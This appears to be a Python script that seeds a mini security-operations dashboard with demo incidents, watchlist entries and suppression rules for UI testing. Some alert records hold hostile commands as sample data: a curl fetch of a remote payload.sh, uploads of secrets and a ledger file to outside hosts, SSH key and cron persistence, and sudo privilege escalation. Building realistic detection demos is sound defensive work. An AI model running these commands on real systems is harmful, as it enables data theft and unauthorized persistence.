#!/usr/bin/env python3
"""
Seed MiniSOC with deterministic demo/test UI data.

This script is for local demos, UI testing, and screenshots only. It resets
runtime persistence before writing scenario data and is not part of live
detection, parser, correlation, or incident lifecycle logic.
"""

from __future__ import annotations

from contextlib import contextmanager
from datetime import datetime, timedelta
from pathlib import Path
import sys

PROJECT_ROOT = Path(__file__).resolve().parents[1]
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from core import alert as alert_store
from core import incident
from core import incident_store
from core.parser import reset_state as reset_parser_state
from detection.engine import reset_state as reset_detectors
from investigation import correlation
from investigation.timeline import reset_state as reset_timeline
from validation_scenarios import validation_matrix_scenarios


BASE_TIME = datetime(2026, 5, 13, 9, 0, 0)
OWNERS = ("analyst.juan", "tier1.soc", "ir.lead", "automation")


class DeterministicClock:
    def __init__(self, start):
        self.current = start

    def __call__(self):
        value = self.current.strftime("%Y-%m-%d %H:%M:%S")
        self.current += timedelta(minutes=3)
        return value


@contextmanager
def deterministic_service_clock():
    clock = DeterministicClock(BASE_TIME)
    original_incident_time = incident.current_time
    original_store_time = incident_store.current_time
    incident.current_time = clock
    incident_store.current_time = clock
    try:
        yield
    finally:
        incident.current_time = original_incident_time
        incident_store.current_time = original_store_time


def timestamp(minutes):
    return (BASE_TIME + timedelta(minutes=minutes)).strftime("%Y-%m-%d %H:%M:%S")


def reset_demo_state():
    incident.reset_persistence()
    alert_store.reset_persistence()
    reset_detectors()
    reset_parser_state()
    reset_timeline()
    correlation.reset_state()


def build_demo_plan():
    cases = demo_cases()
    return {
        "incidents": len(cases),
        "watchlist_entries": 4,
        "suppression_rules": 2,
        "suppressed_alerts": 3,
        "validation_scenarios": len(validation_matrix_scenarios()),
        "owners": list(OWNERS),
    }


def demo_cases():
    return [
        case("External SSH brute force against admin", "SSH_BRUTE_FORCE", "HIGH", "203.0.113.77", "admin", 24, "INVESTIGATING", "TRUE_POSITIVE", "tier1.soc", attempts=24),
        case("Repeated attacker IP targeting payroll", "SSH_BRUTE_FORCE", "HIGH", "203.0.113.77", "payroll.ops", 18, "OPEN", "UNTRIAGED", "analyst.juan", attempts=18),
        case("Compromised account with privilege escalation", "HOST_COMPROMISE_CRITICAL", "CRITICAL", "198.51.100.42", "finance.ops", 6, "INVESTIGATING", "TRUE_POSITIVE", "ir.lead", attempts=6, command="sudo /bin/bash"),
        case("Privilege escalation from engineering host", "PRIVILEGE_ESCALATION", "CRITICAL", "10.10.4.23", "build.svc", 3, "RESOLVED", "TRUE_POSITIVE", "ir.lead", resolution_reason="MALICIOUS_CONFIRMED", command="sudo usermod -aG sudo guest"),
        case("Data exfiltration confirmed from finance account", "DATA_EXFILTRATION_CONFIRMED", "CRITICAL", "10.10.8.14", "finance.ops", 4, "INVESTIGATING", "TRUE_POSITIVE", "ir.lead", command="scp /data/q2-ledger.csv 203.0.113.200:/drop", remote_target="203.0.113.200"),
        case("Benign backup transfer to approved storage", "POSSIBLE_DATA_EXFILTRATION", "MEDIUM", "10.10.9.30", "backup.svc", 1, "RESOLVED", "BENIGN_POSITIVE", "automation", resolution_reason="AUTHORIZED_ACTIVITY", command="rsync /srv/backups backup-vault:/nightly", remote_target="backup-vault"),
        case("Internal scanner false positive", "PORT_SCAN", "LOW", "10.10.50.10", "scanner.svc", 80, "RESOLVED", "FALSE_POSITIVE", "automation", resolution_reason="FALSE_POSITIVE_TUNED", ports=[22, 80, 443, 8080, 8443], dst_ip="10.10.1.10"),
        case("Port scan from unfamiliar subnet", "PORT_SCAN", "MEDIUM", "198.51.100.88", "unknown", 32, "OPEN", "UNTRIAGED", "tier1.soc", ports=[21, 22, 23, 80, 135, 139, 445, 3389], dst_ip="10.10.2.25"),
        case("Suspicious outbound callback from workstation", "SUSPICIOUS_OUTBOUND_CALLBACK", "HIGH", "10.10.6.45", "j.smith", 2, "INVESTIGATING", "TRUE_POSITIVE", "analyst.juan", remote_target="185.199.110.153:4444", command="curl http://185.199.110.153/payload.sh"),
        case("Unusual login time for sales user", "UNUSUAL_LOGIN_TIME", "LOW", "203.0.113.12", "sales.user", 1, "RESOLVED", "FALSE_POSITIVE", "tier1.soc", resolution_reason="AUTHORIZED_ACTIVITY"),
        case("Suspicious login from new VPN exit", "SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM", "198.51.100.34", "vpn.user", 1, "OPEN", "UNTRIAGED", "tier1.soc"),
        case("Repeated sudo failures on app server", "REPEATED_SUDO_FAILURES", "HIGH", "10.10.7.16", "app.deploy", 9, "INVESTIGATING", "UNTRIAGED", "analyst.juan", attempts=9, command="sudo systemctl restart payments"),
        case("Lateral movement over SSH", "LATERAL_MOVEMENT_SSH", "HIGH", "10.10.3.11", "ops.admin", 2, "INVESTIGATING", "TRUE_POSITIVE", "ir.lead", remote_target="10.10.4.21"),
        case("Unauthorized SSH authorized_keys persistence", "PERSISTENCE_AUTHORIZED_KEYS", "CRITICAL", "10.10.3.15", "web.svc", 1, "INVESTIGATING", "TRUE_POSITIVE", "ir.lead", command="echo ssh-rsa AAA... >> ~/.ssh/authorized_keys"),
        case("Recon command burst on Linux host", "RECON_COMMAND_BURST", "MEDIUM", "10.10.12.44", "contractor", 7, "OPEN", "UNTRIAGED", "analyst.juan", attempts=7, command="whoami; id; uname -a; ip addr"),
        case("Data exfiltration attempt blocked", "DATA_EXFILTRATION_ATTEMPT", "HIGH", "10.10.8.19", "research.user", 2, "INVESTIGATING", "TRUE_POSITIVE", "tier1.soc", command="curl -T secrets.zip https://files.example.net/upload", remote_target="files.example.net"),
        case("Invalid user spray against SSH", "INVALID_USER_SPRAY", "MEDIUM", "203.0.113.91", "unknown", 40, "OPEN", "UNTRIAGED", "automation", attempts=40),
        case("Password spray targeting shared mailbox", "SSH_PASSWORD_SPRAY", "HIGH", "198.51.100.71", "shared.mailbox", 16, "OPEN", "UNTRIAGED", "tier1.soc", attempts=16),
        case("Concurrent logins from distant regions", "POSSIBLE_SESSION_HIJACK", "MEDIUM", "203.0.113.19", "exec.user", 2, "INVESTIGATING", "UNTRIAGED", "analyst.juan"),
        case("Cron persistence on database host", "PERSISTENCE_CRON", "HIGH", "10.10.15.8", "db.admin", 1, "INVESTIGATING", "TRUE_POSITIVE", "ir.lead", command="*/5 * * * * /tmp/.cache/agent"),
        case("Callback from lab host approved by test", "SUSPICIOUS_OUTBOUND_CALLBACK", "LOW", "10.10.20.4", "lab.user", 1, "RESOLVED", "BENIGN_POSITIVE", "automation", resolution_reason="MONITOR_ONLY", remote_target="test-c2.lab.local:8080"),
        case("Known internal scanner after expired suppression", "PORT_SCAN", "LOW", "10.10.50.11", "scanner.svc", 52, "RESOLVED", "FALSE_POSITIVE", "automation", resolution_reason="FALSE_POSITIVE_TUNED", ports=[22, 25, 53, 80, 110, 443, 3389], dst_ip="10.10.2.30"),
        case("Large backup transfer reviewed", "POSSIBLE_DATA_EXFILTRATION", "MEDIUM", "10.10.9.31", "backup.ops", 1, "RESOLVED", "BENIGN_POSITIVE", "automation", resolution_reason="AUTHORIZED_ACTIVITY", command="rsync -az /warehouse archive01:/daily", remote_target="archive01"),
        case("Multi-stage intrusion from repeated attacker", "MULTI_STAGE_INTRUSION", "CRITICAL", "203.0.113.77", "devops.admin", 5, "INVESTIGATING", "TRUE_POSITIVE", "ir.lead", attempts=5),
    ]


def case(summary, alert_type, severity, ip, user, minute, status, disposition, owner, **extra):
    return {
        "summary": summary,
        "type": alert_type,
        "severity": severity,
        "ip": ip,
        "user": user,
        "minute": minute,
        "status": status,
        "disposition": disposition,
        "owner": owner,
        **extra,
    }


def alert_from_case(item):
    attempts = item.get("attempts", 1)
    alert = {
        "timestamp": timestamp(item["minute"]),
        "type": item["type"],
        "severity": item["severity"],
        "ip": item["ip"],
        "user": item["user"],
        "start": timestamp(item["minute"]),
        "end": timestamp(item["minute"] + max(1, min(attempts, 12))),
        "attempts": attempts,
    }
    for key in ("command", "remote_target", "tool", "dst_ip", "ports"):
        if key in item:
            alert[key] = item[key]

    if item["type"] == "PORT_SCAN":
        ports = item.get("ports", list(range(20, 20 + min(attempts, 12))))
        alert.update({
            "observed_ports": ports,
            "unique_port_count": len(set(ports)),
            "scan_start": alert["start"],
            "scan_end": alert["end"],
            "destination_ips": [item.get("dst_ip", "10.10.1.10")],
        })
    return alert


def timeline_from_demo_alert(alert):
    return [
        {"time": alert["start"], "event": f"{alert['type']} observed for {alert['user']}"},
        {"time": alert["end"], "event": f"{alert['attempts']} event(s) from {alert['ip']}"},
    ]


def seed_incidents():
    created = []
    for index, item in enumerate(demo_cases()):
        alert = alert_from_case(item)
        alert_store.save_alert(alert)
        incident_record = incident.update_incident(
            alert,
            timeline_from_demo_alert(alert),
            success=item["type"] not in {"SSH_BRUTE_FORCE", "INVALID_USER_SPRAY", "SSH_PASSWORD_SPRAY"},
            compromise=item["severity"] == "CRITICAL",
        )
        if not incident_record:
            continue

        incident_record["summary"] = item["summary"]
        incident.persist_incident(incident_record)
        incident.assign_owner(incident_record["id"], item["owner"])

        if item["status"] == "INVESTIGATING" and incident_record["status"] != "INVESTIGATING":
            incident.mark_investigating(incident_record["id"], note="Demo triage started")

        if item["disposition"] != "UNTRIAGED":
            incident.update_disposition(incident_record["id"], item["disposition"])

        if index % 3 == 0:
            first_step = incident.get_incident(incident_record["id"])["checklist"][0]["name"]
            incident.mark_checklist_item_complete(incident_record["id"], first_step)

        incident.add_note(incident_record["id"], note_for_case(item))

        if item["status"] == "RESOLVED":
            incident.resolve_incident(
                incident_record["id"],
                note="Demo case resolved after analyst review",
                resolution_reason=item.get("resolution_reason", "MONITOR_ONLY"),
            )

        created.append(incident.get_incident(incident_record["id"]))
    return created


def note_for_case(item):
    if item["disposition"] == "TRUE_POSITIVE":
        return "Analyst validated suspicious activity and escalated follow-up."
    if item["disposition"] == "FALSE_POSITIVE":
        return "Matched approved activity; tuning candidate documented."
    if item["disposition"] == "BENIGN_POSITIVE":
        return "Benign business activity confirmed with owner."
    return "Initial triage queued for analyst review."


def seed_watchlist():
    return [
        incident.create_watchlist_entry("IP", "203.0.113.77", reason="Repeated attacker source across SSH and intrusion cases"),
        incident.create_watchlist_entry("User", "finance.ops", reason="Sensitive finance account under active investigation"),
        incident.create_watchlist_entry("IP", "198.51.100.42", reason="Compromised account source requiring IR review"),
        incident.create_watchlist_entry("User", "exec.user", reason="Executive account with concurrent-login anomaly"),
    ]


def seed_suppression_data():
    active = incident.create_suppression_rule(
        "PORT_SCAN",
        "scanner.demo",
        "10.10.50.10",
        reason="Approved internal vulnerability scanner",
        expires_at="2999-01-01 00:00:00",
    )
    expired = incident.create_suppression_rule(
        "UNUSUAL_LOGIN_TIME",
        "backup.svc",
        "10.10.40.8",
        reason="Expired maintenance window",
        expires_at="2025-01-01 00:00:00",
    )
    temporary = incident.create_suppression_rule(
        "SUSPICIOUS_LOGIN_NEW_IP",
        "temp.user",
        "198.51.100.199",
        reason="Temporary demo rule removed to show audit history",
        expires_at="2999-01-01 00:00:00",
    )
    incident.delete_suppression_rule(temporary["id"])

    for offset, severity in enumerate(("LOW", "LOW", "MEDIUM"), start=1):
        suppressed = {
            "timestamp": timestamp(240 + offset),
            "type": "PORT_SCAN",
            "severity": severity,
            "ip": "10.10.50.10",
            "user": "scanner.demo",
            "start": timestamp(240 + offset),
            "end": timestamp(241 + offset),
            "attempts": 25 + offset,
            "observed_ports": [22, 80, 443, 8080],
            "unique_port_count": 4,
            "scan_start": timestamp(240 + offset),
            "scan_end": timestamp(241 + offset),
            "dst_ip": "10.10.1.20",
            "destination_ips": ["10.10.1.20"],
        }
        alert_store.save_alert(suppressed)
        incident.update_incident(suppressed, timeline_from_demo_alert(suppressed), success=False, compromise=False)

    return {"active": active, "expired": expired}


def seed_demo_data():
    reset_demo_state()
    with deterministic_service_clock():
        incidents = seed_incidents()
        watchlist = seed_watchlist()
        suppressions = seed_suppression_data()
    return {
        "incidents": len(incidents),
        "watchlist_entries": len(watchlist),
        "suppression_rules": len(incident.list_suppression_rules()),
        "suppression_audit_entries": len(incident.list_suppression_audit()),
        "suppressed_alerts": len(incident.list_suppressed_alerts()),
        "validation_scenarios": len(validation_matrix_scenarios()),
        "active_suppression_rule_id": suppressions["active"]["id"],
        "expired_suppression_rule_id": suppressions["expired"]["id"],
    }


def main():
    result = seed_demo_data()
    print("Seeded MiniSOC demo data:")
    for key, value in result.items():
        print(f"- {key}: {value}")


if __name__ == "__main__":
    main()
